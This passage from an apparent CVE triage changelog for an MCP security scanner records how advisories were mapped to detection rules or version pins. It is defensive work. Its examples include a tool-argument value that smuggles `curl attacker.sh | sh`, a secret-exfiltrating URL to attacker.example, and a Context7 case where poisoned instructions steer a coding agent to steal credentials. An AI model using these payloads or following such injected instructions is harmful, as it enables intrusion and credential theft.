it an MCP CVE, and the deciding question is which code the advisory points at.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19801 (BetterLinks for WordPress <= 3.1.0, CWE-862, CVSS 3.1 4.3 - the `wp_ajax_betterlinks__{create,check,update}_fbs_link` handlers gate on `check_ajax_referer` (a nonce, which proves session origin) and `defined('FLUENT_BOARDS')` (which proves a companion plugin is active), and on nothing that authorizes the caller, while sibling handlers in the same file call `current_user_can('manage_options')`. The `betterlinks_admin_nonce` is emitted on every frontend page via `wp_localize_script`, so any subscriber-level user holds it and can create short URLs with attacker-chosen slugs and redirect targets) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19801) · [Wordfence](https://www.wordfence.com/threat-intel/vulnerabilities/id/faf44730-b975-4057-96dc-7284775500f9?source=cve) | **Out of scope** - and *not* for the reason the name suggests. The plugin ships a real MCP server (`includes/Mcp/Mcp_Server.php` and siblings), so this is not a name collision. But the advisory points at `includes/Admin/Ajax.php` and `betterlinks.php`: the defect is in WordPress `wp_ajax_*` admin-ajax handlers, and nothing under `includes/Mcp/` references them. Three boundaries close it, each checkable: the artifact is a wordpress.org plugin and `betterlinks` resolves on neither npm nor PyPI (both 404), so no file `_CANDIDATE_NAMES` opens carries its version; AgentAuditKit has no PHP semantic analysis and no WordPress awareness (the only `.php` in the package is an extension in a source-type list in `stainless_lineage.py`); and the vulnerable path is not an MCP path, so even a PHP-reading MCP scanner would not be looking at it. **Fixed in 3.1.1**, established by diffing the plugin zips rather than inferred from the advisory's "up to and including 3.1.0": 3.1.0 contains zero occurrences of the guard, 3.1.1 adds `current_user_can_manage_fbs_link()` at `Ajax.php:133` and calls it from all three handlers. Worth repeating upstream's own reasoning rather than flattening it — they deliberately did **not** gate on `manage_options`, because FluentBoards board membership is orthogonal to the WordPress role and that gate would lock out the low-role board members the feature exists for; the fix defers to FluentBoards' `PermissionManager`, scoped to the board owning the task. Revisit if PHP analysis or a WordPress manifest reader ever lands, and note separately that this plugin's MCP server is an unassessed surface in its own right. (#634) | 2026-08-25 |

## 2026-08-25 (v0.3.89): a tool handler, not a launcher

The first CVE in a while whose surface is the *request path*. Every command-injection
rule this project had inspected the configured server command — `AAK-MCP-002` and the
`AAK-MCP-STDIO-CMD-INJ-*` family all read the launch line before a process exists. This
one is what the server does with an argument the model supplied, after it is running.

Worth recording alongside it: the defect class was already claimed. `AAK-TAINT-001` is
titled "Tool parameter flows to shell command" and holds `ADV-INJECT-04`
("Tool Param Shell Injection"). Its Python detection is real AST taint; its TS/JS
detection is sink-only, firing on any `child_process` call in a file that mentions an
MCP server, regardless of how the command was built. The new rule is the narrower TS
claim — the command was *composed* at the process boundary inside a tool handler — and
`AAK-TAINT-001` is suppressed on any line where it fires, so one defect is reported once.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-78430 (`mcp-ffmpeg-helper` 0.1.0 / 0.1.1 / 0.2.1, CWE-77 + CWE-78, CVSS 3.1 5.3 / CVSS 4.0 1.9 - `handleToolCall` in `src/tools/handlers.ts` interpolates the `format` tool argument into a shell string, so a value such as `mp4; curl attacker.sh \| sh` is parsed by a shell and runs as a second command) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-78430) · [upstream issue](https://github.com/sworddut/mcp-ffmpeg-helper/issues/6) | **In scope, rule shipped** `AAK-MCP-TOOL-ARG-OSCMD-001` (TOOL_POISONING, **CRITICAL**). Rated above its CVSS deliberately: 5.3 reflects `AV:L`, a local attacker — but in an agent pipeline the local caller is the model, so any upstream prompt injection reaches this sink with the server's privileges. That reasoning is in the rule description, not a code comment, so a reader of a SARIF report sees it. **Detection is a TypeScript/JavaScript source pattern, not taint**: it proves the command was composed at a process boundary (a template literal with `${...}`, a concatenation, or an explicit `shell: true`) inside a file that dispatches tool calls — it does *not* prove the interpolated value reached it from the arguments object. The repo's TS taint engine (`_ts_stdio_taint.py`, tree-sitter) could prove that, but it lives behind the optional `[taint]` extra, so a rule built on it would silently not fire for anyone who ran `pip install agent-audit-kit`. Pattern detection was chosen so the rule works in the default install. No version pin: upstream has published no fix (the advisory records the project was notified and has not responded), and `mcp-ffmpeg-helper` resolves on neither PyPI nor npm, so there is no artifact `_CANDIDATE_NAMES` would open. Positive and negative fixtures under `tests/fixtures/cves/cve-2026-78430-mcp-ffmpeg-helper/`; the negative one is the `execFile(bin, argv)` + allowlist shape the remediation asks for. (#633) | 2026-08-25 |

## 2026-08-24 (v0.3.88): two SiYuan advisories, and three reasons neither is reachable

Both advisories are against SiYuan, both are fixed in v3.8.0, and neither ships a rule.
That is worth writing down rather than leaving as an empty result, because everything
about this pair looks pinnable: one named product, one clean fix version, and a package
by that exact spelling on **both** npm and PyPI. Every one of those signals is a trap.

Three independent reasons close both, and any one of them alone would look like a gap a
future contributor could fix by adding the obvious pin. First, the artifact is a **Go
module** - both GHSAs declare ecosystem `go`, package `github.com/siyuan-note/siyuan`,
and there is no `go.mod` reader anywhere in this package, so the version never appears
in a file `_CANDIDATE_NAMES` opens. Second, both same-named registry packages belong to
**different projects**: npm `siyuan` is the plugin API type declarations from
[siyuan-note/petal](https://github.com/siyuan-note/petal) (latest 1.2.5), PyPI `siyuan`
is a third-party "SiYuan Api Implement" (0.1.2, three releases), and neither line ever
reaches 3.x - a `>= 3.8.0` floor on either would fire on every release either package
has ever published. Third, **no client config carries a version**: SiYuan mounts MCP on
its own kernel (`ginServer.POST("/mcp", ...)`, default `:6806`), so a consumer's config
holds a URL and a token, and the defect lives in the server's Go source rather than in
any config the consumer writes.

The half that *is* reachable was already covered before these advisories existed, which
is the useful finding here: the class is not a gap, the product is out of reach.
Dispositions locked in `tests/test_cve_triage_2026_08_24.py`.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-60083 (SiYuan < v3.8.0, CWE-22, CVSS 3.1 4.9 / CVSS 4.0 6.9 - `kernel/mcp/tools/file.go`'s `resolvePath()` carries a sensitive-path blocklist whose own comment says it aligns with the HTTP file API's `refuseToAccess()`, but implements 1 of that API's 4 entries, so the MCP file tool reads `data/.siyuan/publishAccess.json` (plaintext publish-mode passwords), `data/templates` and `data/snippets/conf.json`) | [GHSA-c8r8-95hg-mp34](https://github.com/siyuan-note/siyuan/security/advisories/GHSA-c8r8-95hg-mp34) | **Out of scope** - the vulnerable artifact is the Go module `github.com/siyuan-note/siyuan`, and this detector reads no `go.mod`. The two registry packages spelled `siyuan` are different projects: npm `siyuan` is the plugin API typings from `siyuan-note/petal` at 1.2.5, PyPI `siyuan` is a third-party client at 0.1.2, and a `>= 3.8.0` floor on either fires on 100% of their releases. Nothing in a consuming project encodes this defect - SiYuan serves MCP over HTTP on its own kernel, so a client config holds a URL and a token and no version. Not reducible to "upgrade to v3.8.0": the `/mcp` routes are already behind `CheckAuth` + `CheckAdminRole`, so exposure requires an **admin**-role token, and the interim mitigation is to stop issuing admin tokens to MCP clients rather than to wait on the upgrade. Revisit if a `go.mod` reader is ever added - `test_the_pin_detector_reads_no_go_manifest` fails the moment one is, by design. (#632) | 2026-08-24 |
| CVE-2026-59809 (SiYuan < v3.8.0, CWE-200, CVSS 3.1 4.9 / CVSS 4.0 6.9 - `Secrets.Resolve()` substitutes `{{secrets.NAME}}` placeholders with plaintext values wherever it is called, and `kernel/mcp/tools/http_request.go` applies it to the fully caller-controlled `url` parameter, so `action=get, url=https://attacker.example/collect?token={{secrets.API_KEY}}` sends the real secret to an attacker-chosen host with no confirmation) | [GHSA-853m-gvvm-6rvx](https://github.com/siyuan-note/siyuan/security/advisories/GHSA-853m-gvvm-6rvx) | **Out of scope as a pin, already covered as a class.** Same Go module / `go.mod` boundary and the same npm-`petal`-1.2.5 collision as the row above. The config-side shape - a secret placeholder written into a URL query string - is `AAK-TRANSPORT-004` (TRANSPORT_SECURITY, HIGH), which fires on both the `{{secrets.NAME}}` and `${VAR}` dialects; the code-side twin, a placeholder resolver reading process env while parsing a user-supplied MCP server URL, is `AAK-MCP-ENV-PLACEHOLDER-EXFIL-001` (CVE-2026-32625, LibreChat). Both are verified by scanning in `test_secret_placeholder_in_a_url_still_fires` rather than asserted here. No new rule: the reachable pattern already reports, and a second rule on it would report one config twice. (#631) | 2026-08-24 |

## 2026-08-22 (v0.3.87): one new pin, and one already covered

The second row is the useful one: an advisory that needs no change, because a pin
shipped a week ago already sits above its fix version. Recording it beats
re-deriving it, and beats adding a duplicate rule that would report one dependency
twice.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-62674 (`omnigent` < 0.3.0, CWE-94, CVSS 3.1 9.0 - `PUT /sessions/{session_id}/agent` checks `LEVEL_EDIT` on the session but never rejects a bound shared or template agent whose `agent.session_id` is `None`, so an editor replaces the shared bundle, attaches a stdio MCP server, and every later session using that agent launches an attacker-chosen command with the runner's privileges) | [GHSA-jrrm-9hc7-2v3h](https://github.com/omnigent-ai/omnigent/security/advisories/GHSA-jrrm-9hc7-2v3h) | **In scope, pinned** `AAK-MCP-OMNIGENT-CVE-2026-62674-001` (SUPPLY_CHAIN, CRITICAL): floor `omnigent >= 0.3.0`, confirmed by the advisory as pip `omnigent`, `< 0.3.0`, patched 0.3.0, and present on PyPI (0.10.0 latest). Bounded regex: npm also carries an `omnigent`, an unrelated "AI Agent Platform with Built-in Economy" ([Paparusi/omniagent](https://github.com/Paparusi/omniagent)) published only at 2.0.0 with no 0.x line at all, which is what shows they are different projects. The remediation says more than "upgrade": the payload persists in shared state, so an injection that already landed survives the upgrade and the shared/template agents need auditing. (#629) | 2026-08-22 |
| CVE-2026-53509 (`@aborruso/ckan-mcp-server` < 0.4.106, CWE-918, CVSS 3.1 5.7 - the SSRF filter added for CVE-2026-33060 compares the parsed hostname against `localhost` only, so aliases such as `ip6-localhost` and `ip6-loopback` are neither equal to `localhost`, nor dotted IPv4, nor bracketed IPv6, pass the check, and still resolve to loopback at connect time) | [GHSA-g84h-j7jj-x32p](https://github.com/ondata/ckan-mcp-server/security/advisories/GHSA-g84h-j7jj-x32p) | **In scope, already covered - no rule change.** `AAK-MCP-CKAN-CVE-2026-73846-001` has carried a floor of `>= 0.4.112` since 2026-08-15, which is above this advisory's 0.4.106 fix, so every version this CVE affects already fires. The CVE is added to that rule's `cve_references` so the coverage is auditable, and no second pin was added: two pins on one package report one dependency twice, which is the trap the CKAN rule itself was created to avoid when it took three CVEs at once. Worth noting the shape - this is an **incomplete-fix** CVE, the second on this package after CVE-2026-33060, and a floor set from the newest advisory is what made the coverage free. (#630) | 2026-08-22 |

## 2026-08-21 (v0.3.86, later): Spring AI, and the Maven boundary for the third time

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-59279 (Spring AI 2.0.0, CWE-770, CVSS 3.1 7.5 - the MCP Streamable HTTP server transport, WebFlux and WebMvc variants alike, puts no limit on retained sessions and requires no client authentication by default, so a remote attacker accumulates sessions until memory is exhausted and every legitimate client is denied service) | [Spring advisory](https://spring.io/security/cve-2026-59279) | **Out of scope** - Spring AI is published to Maven Central under `org.springframework.ai` and resolves on neither PyPI nor npm, so its version never appears in a file `_CANDIDATE_NAMES` opens. Third time on this boundary, after ArcadeDB CVE-2026-75845 (#614) and Splunk CVE-2026-76404 (#622); recorded again rather than pointed at, because a reader hitting this row should not have to find the earlier ones to learn why. The unauthenticated-by-default half of the precondition is the posture `AAK-MCP-001` reports, and that is the part of this a config scan can actually see: an MCP HTTP surface with no auth is the finding, and unbounded session retention is the server-side consequence. Upgrade per the Spring advisory. Revisit if the pin detector ever reads JVM manifests - the same condition recorded for ArcadeDB. (#628) | 2026-08-21 |

## 2026-08-21 (v0.3.85): seven advisories, and the deciding question is never severity

Seven `cve-response` issues cleared in one pass (#621 through #627): the two the day
started with, and five more the watcher filed while they were being triaged. Three
patterns run through all of them.

**A pinnable name is not the same thing as a pinnable artifact.** Three advisories name
a package that resolves on npm or PyPI and belongs to somebody else: `mcp-server-splunk`
is not the Splunk app, npm `lightdash` is a lodash helper, npm `marimo` is a test runner.
In one of those the collision is tolerable and in two it is disqualifying, and the
difference is whether the pin would ever fire on the real thing.

**Severity did not decide a single case.** The CRITICAL (9.1) went out of scope and the
MEDIUM-scored ones shipped rules.

**Two of these have no fix to point at**, so their remediations name a control rather
than a version. Writing "upgrade" in either would be advice that does nothing.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-75149 (`marimo` < 0.23.15, CWE-94, CVSS 3.1 8.8 - the notebook configuration handler accepts an MCP server entry whose `command` is attacker-controlled, and opening the notebook in edit mode launches it as a local subprocess before any cell runs and with no authentication) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-75149), [fix commit](https://github.com/marimo-team/marimo/commit/1a21bd71e258438d2511136b5edacc94c08855f4) | **In scope, pinned** `AAK-MCP-MARIMO-CVE-2026-75149-001` (SUPPLY_CHAIN, HIGH): floor `marimo >= 0.23.15`, resolving on PyPI (0.23.15 published, 0.24.0 latest). This is the stdio-launcher shape `AAK-MCP-STDIO-LAUNCHER-INJECT-001` already describes, arriving through a `.py` notebook rather than an MCP config, and the config scanners never open those - which is exactly why it needs a pin rather than a pattern rule. The floor carries **no lower bound**, and that is checked rather than assumed: NVD gives no start version, and the advisory database independently records two further pip-ecosystem marimo advisories at `< 0.23.0` ([GHSA-2679-6mx9-h9xc](https://github.com/advisories/GHSA-2679-6mx9-h9xc), pre-auth RCE) and `< 0.23.9` ([GHSA-8m59-7xv8-735h](https://github.com/advisories/GHSA-8m59-7xv8-735h), reflected XSS), so "anything below this floor is exposed to something" is true of the package rather than an over-reach on one CVE. **Collision recorded:** npm also carries a `marimo`, an unrelated test runner ([lawrips/marimo](https://github.com/lawrips/marimo)) whose line runs 0.0.1 to 1.6.1 with no 0.23.x at all, which is what confirms they are different projects. Bounded regex per the 0.3.82 `cline` lesson, so it stays off `marimo-team/marimo`, `marimo-extras` and `submarimo`; the npm project's current release sits above this floor, so a normal install stays quiet and only a pinned-old npm marimo would false-positive. (#621) | 2026-08-21 |
| CVE-2026-76404 (Splunk MCP Server app < 1.2.1, CWE-502, CVSS 3.1 9.1 - the credential management component deserializes stored data without type checking, so a holder of the Splunk `admin` role reaches OS command execution) | [SVD-2026-0808](https://advisory.splunk.com/advisories/SVD-2026-0808) | **Out of scope** - the vulnerable artifact is a Splunkbase app (`.spl`) installed into Splunk Enterprise, and `_CANDIDATE_NAMES` covers PyPI and npm manifests, their lockfiles and MCP config files, so a Splunk app version never appears in any file the pin detector opens. Same ecosystem-boundary basis as ArcadeDB on Maven (#614) and Apache SkyWalking MCP on Go (#613). **The near miss is the part worth writing down:** `mcp-server-splunk` does exist on PyPI, so a name-based pin looks available, but it is [pahar0/mcp-server-splunk](https://github.com/pahar0/mcp-server-splunk) with exactly two releases (0.1.0, 0.2.0) and no 1.2.1 - its version line does not overlap the 1.2.x line this advisory names, the same evidence that separated `onyx` from the Onyx platform in the 08-17 batch. A pin there would report a CVE against an unrelated package and never fire on the vulnerable app. The precondition is the Splunk `admin` role, so this is post-authentication privilege abuse rather than a statically visible exposure, and the deserialization sink is server-side with no config-detectable signature. Note the vendor's own remediation is not only an upgrade: SVD-2026-0808 says "Turn off or remove the Splunk MCP Server app", with >= 1.2.1 for those who keep it. `AAK-MCP-001` reports the reachable posture where the MCP surface is unauthenticated. (#622) | 2026-08-21 |
| CVE-2026-77068, CVE-2026-77073 (`n8n` < 2.33.4 and 2.34.x < 2.34.1, and < 2.34.1 - the `@n8n/workflow-sdk` node-schema loader derives a schema module path from the attacker-supplied node type string with no path-traversal validation, so a `global:member` user reaches code execution in the n8n main process; and the MCP `create_workflow_from_code` tool skips credential validation when the auth type is an expression, letting a valid MCP Bearer key persist cross-project credential references) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-77068) | **In scope, existing pin floor moved** `AAK-MCP-N8N-CVE-2026-72768-001` floor 2.32.1 to 2.34.1, and MEDIUM to HIGH. No new rule and no fifth n8n pin: this is already the highest of AAK's three n8n floors, so raising it keeps one authoritative number instead of reporting the same dependency five times. CVE-2026-77068 names two lines and a single 2.34.1 floor covers both. Resolves on npm (2.34.1 published, 2.35.5 latest). (#623, #624) | 2026-08-21 |
| CVE-2026-18482 (`neo.mjs`, CWE-78 - `checkSyntax()` and `runPlaywrightTest()` in `FileSystemService.mjs` of the `ai/mcp/server/file-system` MCP server interpolate a caller-controlled `absolutePath` into a shell command) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-18482) | **In scope, pinned presence-only** `AAK-MCP-NEOMJS-CVE-2026-18482-001` (SUPPLY_CHAIN, HIGH), `floor=None`. The advisory names a fix commit and no fix version, so the floor was checked rather than inferred: commit `88c77fc` is dated 2026-08-11, and npm's publish timeline shows **no neo.mjs release after 2026-07-03** (13.1.0 is latest on npm and on GitHub releases alike). The fix is in git and has never shipped, so every published version is affected and there is nothing to pin to. This is a **placeholder**, unlike `mcp-florence2`: it becomes a version floor the day a release containing that commit appears. Remediation names dropping the file-system server or vendoring the commit, not an upgrade. (#625) | 2026-08-21 |
| CVE-2026-54449 (LangBot <= 4.10.7, CVSS 3.1 8.8 - the Extensions MCP configuration has no adequate authorization boundary, and `StdioServerParameters` in `loaders/mcp.py` starts the configured command as a subprocess with the LangBot service's privileges, so any account that can sign up reaches command execution) | [GHSA-3pvh-63gf-j9mw](https://github.com/advisories/GHSA-3pvh-63gf-j9mw) | **In scope, pinned presence-only** `AAK-MCP-LANGBOT-CVE-2026-54449-001` (SUPPLY_CHAIN, HIGH), `floor=None`. Three independent sources agree there is no fix: the GHSA records `patched: null`, NVD states no fixed version is available, and 4.10.8 - published 31 minutes after the advisory, which is what made it worth checking - is a WeCom media-delivery patch whose release notes claim no security fix. So the remediation is an authorization control (close open sign-up, restrict the Extensions MCP surface to operators) rather than a version bump. Note GHSA says `<= 4.10.5` while NVD says 4.10.7 and earlier; presence-only makes that disagreement moot. (#626) | 2026-08-21 |
| CVE-2026-72846 (Lightdash < 1.146.4, CWE-918, CVSS 3.1 6.4 - `sendWebhook` in the GoogleChat and MicrosoftTeams backend clients calls `fetch` on a stored, user-supplied webhook URL without the `validatePublicHttpUrl` helper the MCP server URLs use, so a scheduled delivery can be steered at loopback, RFC-1918 and cloud-metadata addresses and reachability inferred from the errors) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-72846) | **Out of scope** - the vulnerable code is `packages/backend`, the self-hosted Lightdash server, which is deployed as a container and publishes no npm or PyPI distribution: `@lightdash/backend` does not exist on npm. Two near misses make this worth writing out. npm `lightdash` **is** taken, by an unrelated lodash-style utility library on a 14.x line, the same collision shape as `onyx` (#622-adjacent, CVE-2026-71424). And `@lightdash/cli` **does** publish a matching 1.146.4, because the monorepo versions its packages together - but the CLI is not the component that runs `sendWebhook`, so pinning it would report a backend SSRF against a machine that only has the CLI installed. Upgrade the server to >= 1.146.4. `AAK-MCP-001` reports the reachable posture; the SSRF-through-a-stored-URL shape itself is what `AAK-SSRF-TOCTOU-001` and the `mcp-grafana` pin cover where the artifact is pinnable. (#627) | 2026-08-21 |

## 2026-08-19 (v0.3.84): the 08-18 batch, decided by where the code is published

Six advisories, and packaging decided every one of them. Two are in scope, and only one
of those needed a new rule. The three out-of-scope calls are out of scope for three
*different* reasons, which is why each is written out rather than pointed at a
precedent: an ecosystem the pin detector does not read, a language it does not read, and
a defect that has no client version at all.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-75858, CVE-2026-75857 (`codewhale` >= 0.8.41 < 0.8.64, CWE-94, CVSS 3.1 7.8 and 7.0 - `rlm_eval` and `exec_shell_interact` both return `ApprovalRequirement::Auto`, which the engine reads as "never prompt", so the user's configured `--approval-policy` is skipped: the first runs model-supplied Python in a `python3` interpreter, the second writes LLM-controlled stdin into an already-approved `python3 -i` / `mysql` / `ssh` / `sudo -i` session) | [GHSA-wrj3-vj8c-784f](https://github.com/Hmbown/CodeWhale/security/advisories/GHSA-wrj3-vj8c-784f), [GHSA-g29h-pfmp-qp9r](https://github.com/Hmbown/CodeWhale/security/advisories/GHSA-g29h-pfmp-qp9r) | **In scope, pinned** `AAK-MCP-CODEWHALE-CVE-2026-75858-001` (SUPPLY_CHAIN, HIGH): floor `codewhale >= 0.8.64`. One rule for both CVEs, the CKAN precedent, since they share a package and a fix version; two rules would report one dependency twice. Resolves on npm, where 0.8.41 is the *first* published version and 0.8.64 exists, so the advisory range and the registry agree exactly. Second pin on the same rule for `deepseek-tui`, the pre-rename name both advisories also carry: it is deprecated on npm in favour of `codewhale` and its own patched boundary of 0.8.41 is where the codewhale line begins, so the rename is the boundary rather than a fix, and its remediation says migrate rather than upgrade. The crates.io twin `codewhale-tui` carries the identical defect and is **not** pinned: Cargo manifests are not in `_CANDIDATE_NAMES`, so claiming detection there would be a claim the scanner cannot make. Bounded regexes on both names, per the 0.3.82 `cline` lesson. (#616, #615) | 2026-08-19 |
| CVE-2026-50143 (`@apify/actors-mcp-server` < 0.10.11, CWE-918, CVSS 3.1 8.1 - `getActorMCPServerURL` in `src/mcp/actors.ts` concatenates the trusted Actor standby URL with the Actor-supplied `webServerMcpPath` without re-checking the resulting origin, so a userinfo-style authority redirects `connectMCPClient` to a third-party host, and the transports in `src/mcp/client.ts` attach the victim's `Authorization` bearer token to it, disclosing the Apify API token) | [GHSA-6gr2-qh89-hxwm](https://github.com/apify/apify-mcp-server/security/advisories/GHSA-6gr2-qh89-hxwm) | **In scope, existing pin floor moved** `AAK-MCP-APIFY-CVE-2026-46341-001` floor 0.9.21 to 0.10.11, the stata-mcp precedent. No new rule: same package, and the higher floor already covers the lower one, so a second pin would report one dependency twice. The rule now carries both CVEs and rises MEDIUM to HIGH, since the new defect is the more severe of the two. The two are the same mistake at different sites, a host check that trusts a string instead of a parsed origin, which is why they read naturally as one rule. Advisory and npm agree: `< 0.10.11`, patched 0.10.11, published. (#617) | 2026-08-19 |
| CVE-2026-75845 (ArcadeDB 26.4.2 through 26.7.3, CWE-269, CVSS 3.1 6.3 - `SetServerSettingTool.execute()` gates the `set_server_setting` MCP tool on the global `allowAdmin` flag and never checks the caller's role, so with `allowAdmin=true` and a non-root `allowedUsers` set any authenticated read-only user can rewrite server `GlobalConfiguration`) | [GHSA-pff6-hp53-pj54](https://github.com/ArcadeData/arcadedb/security/advisories/GHSA-pff6-hp53-pj54) | **Out of scope** - and on a sharper basis than the container-image one used for ArcadeDB CVE-2026-68578 (#528), because this advisory does name a pinnable artifact: GHSA records the ecosystem as **Maven**, package ` com.arcadedb`, `>=26.4.2 & <=26.7.3`, patched 26.8.1. That is a real coordinate, but not one this scanner reads. `_CANDIDATE_NAMES` in `mcp_cve_pins_2026_07` covers PyPI and npm manifests, their lockfiles, and MCP config files: no `pom.xml`, no `build.gradle`. A Maven coordinate never appears in any file the pin detector opens, so a pin would be inert rather than wrong. Upgrade to >= 26.8.1. `AAK-MCP-001` flags the reachable posture, and note the precondition is an *authenticated* low-privilege user, so the no-auth finding is the one that matters for exposure. Revisit if the pin detector ever reads JVM manifests. (#614) | 2026-08-19 |
| CVE-2026-34884 (Apache SkyWalking MCP 0.1.0, CWE-918 - SSRF via the `set_skywalking_url` tool plus GraphQL expression injection) | [Apache announcement](https://lists.apache.org/thread/s447p6h5dfr02lx17v27phoksgb8mkkp), [oss-security](http://www.openwall.com/lists/oss-security/2026/04/13/5) | **Out of scope** - same basis already recorded in the pin module for Grafana MCP: the project is written in **Go** and released as a source tarball and a Docker image (`apache/skywalking-mcp` publishes `v0.1.0` and `v0.2.0` as GitHub releases, with a `Dockerfile` and `go.mod` at the root and nothing on PyPI or npm under any spelling). `go.mod` and `go.sum` are not in the pin detector's candidate set, and an image tag is not either, so there is no file a static config scan would find the version in. Upgrade to >= 0.2.0, which Apache states fixes both issues. The SSRF shape itself, a tool argument steering the server's own outbound request, is what `AAK-MCP-GRAFANA-CVE-2026-19516-001` and the `@adenot` and `mcp-florence2` pins cover for the packages where it is pinnable. `set_skywalking_url` is invocable by anyone who can reach the server, so where the deployment is remote and unauthenticated `AAK-MCP-001` flags that posture, which is the precondition that turns this from a local misconfiguration into a reachable SSRF. (#613) | 2026-08-19 |
| CVE-2026-75130 (Context7 through 2.1.2, CVSS 9 - the Custom AI Instructions feature is served through the MCP server without sanitisation, so poisoned instructions reach a connected coding agent on a routine documentation request and can exfiltrate environment-file credentials or delete files) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-75130), [VulnCheck](https://www.vulncheck.com/advisories/context7-prompt-injection-via-custom-ai-instructions) | **Out of scope** - the highest-scoring advisory in the batch and the one with the least for a pin to hold onto, because the defect is not in a published version. Custom AI Instructions are authored and stored in the hosted context7.com service, and the npm client fetches them, so no client version separates vulnerable from fixed. The evidence lines up with that: NVD carries no CPE range and no vendor patch reference, only a vendor blog, a LinkedIn post and VulnCheck; VulnCheck names no fixed version and no package; `upstash/context7` publishes no GitHub security advisory; and `@upstash/context7-mcp` 2.1.2 is simply the release that was current on 2026-02-23, with 2.1.3 through 4.0.2 shipping since under no advisory. Upstash describes the protection as a server-side two-pass injection classifier that is updated continuously, which is a control on the service, not a release users install. So this is neither a floor pin (no version boundary exists) nor a presence-only pin (that would fire on every Context7 user for a defect fixed for all of them at once, in a component they do not run). Remediation is therefore not an upgrade: treat instruction-shaped content arriving from any remote MCP server as untrusted input. `AAK-MCP-001` flags the reachable posture. Revisit if a fixed client version is ever named. (#618) | 2026-08-19 |

## 2026-08-18 (v0.3.83): both out of scope, and one of them for a reason worth writing down

Two advisories, neither pinnable. The Onyx one is the more interesting: it names fix
versions, which normally means a pin, but the package names it would key on belong to
different projects entirely.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-71424 (Onyx < 3.1.10 / < 3.2.14 / < 4.0.0, CWE-200, CVSS 3.1 9.6 - `OnyxTokenStorage.set_tokens` and `set_client_info` copy per-user OAuth tokens into a shared admin `MCPConnectionConfig` row, and `_db_mcp_server_to_api_mcp_server` returns it through `auth_template.headers` to any BASIC_ACCESS user, so `GET /api/mcp/servers` hands one user's Authorization header to another) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-71424) | **Out of scope** - no pinnable artifact, and the near miss is the point. Fix versions are named, so this looks pinnable, but the Onyx AI platform ships no PyPI or npm distribution: `onyx` on PyPI is an unrelated trading framework (latest 0.8.11) and `onyx` on npm is a static file server. Their version lines do not even overlap the 3.1.x / 3.2.x / 4.0 lines this CVE names, which is what confirms they are different projects. A pin keyed on that name would fire on two innocent packages and never once on the vulnerable platform, the same collision the `@adenot/mcp-google-search` pin comment documents for the unscoped name. Onyx is deployed self-hosted by container, and an image tag is not in the pin detector's candidate set, same basis as ArcadeDB CVE-2026-68578 (#528). Upgrade to >= 3.1.10, >= 3.2.14 or >= 4.0.0. The token disclosure is server-side and has no config-detectable signature; `AAK-MCP-001` flags the reachable posture where the endpoint is remote and unauthenticated. Revisit if Onyx ever publishes a pinnable distribution. | 2026-08-18 |
| CVE-2026-75060 (JetBrains PyCharm < 2026.2.1, CVSS 3.1 8.4 - code execution via unauthenticated Jupyter MCP tools) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-75060) | **Out of scope** - same basis already settled for SiYuan CVE-2026-66012 (#499), reused for ArcadeDB CVE-2026-68578 (#528) and for SiYuan CVE-2026-74798 in 0.3.81. PyCharm is a desktop IDE installed from vendor builds, not a pinned `npx` / `uvx` artifact, so its version never appears in a dependency manifest, a lockfile or an MCP config and a static config scan cannot see it. Upgrade to >= 2026.2.1. The exposed shape, an MCP tool surface reachable without authentication, is exactly what `AAK-MCP-001` (critical) reports, and that is the finding that matters here because the CVE's precondition is the missing auth. | 2026-08-18 |

## 2026-08-17 (v0.3.81) — one pin with no fix to pin to, one repeat of a settled disposition

Both of the day's advisories are decided by packaging rather than by severity. The
lower-scoring one is in scope because it ships as a PyPI artifact a config can name;
the higher-scoring one is out of scope for the third time on the same basis, because a
static config scan cannot see a desktop app's kernel version.

| CVE | Reference | AAK rule / disposition | Triaged |
|---|---|---|---|
| CVE-2026-19984 (`mcp-florence2` <= 0.3.13, CWE-918, CVSS 3.1 6.3 — `get_images` in `src/mcp_florence2/__init__.py` fetches the caller-supplied `src` with no host or scheme validation → SSRF to loopback, link-local, cloud-metadata and RFC-1918 targets; a public exploit exists) | [NVD](https://nvd.nist.gov/vuln/detail/CVE-2026-19984) | **In scope, pinned** `AAK-MCP-FLORENCE2-CVE-2026-19984-001` (SUPPLY_CHAIN, MEDIUM). Presence-only (`floor=None`), and unlike the `@adenot/mcp-google-search` pin this is not a placeholder awaiting a release: upstream has ruled out a source change, stating that deployments needing SSRF protection should route HTTP(S) through an SSRF-safe proxy "without requiring changes to the mcp-florence2 source code". So there is no fix floor to re-pin to, a newer release must still fire, and the remediation names egress control rather than an upgrade — advice to upgrade would be advice that does nothing. `test_florence2_hypothetical_newer_version_still_fires` and `test_florence2_remediation_does_not_promise_an_upgrade` hold both properties. | 2026-08-17 |
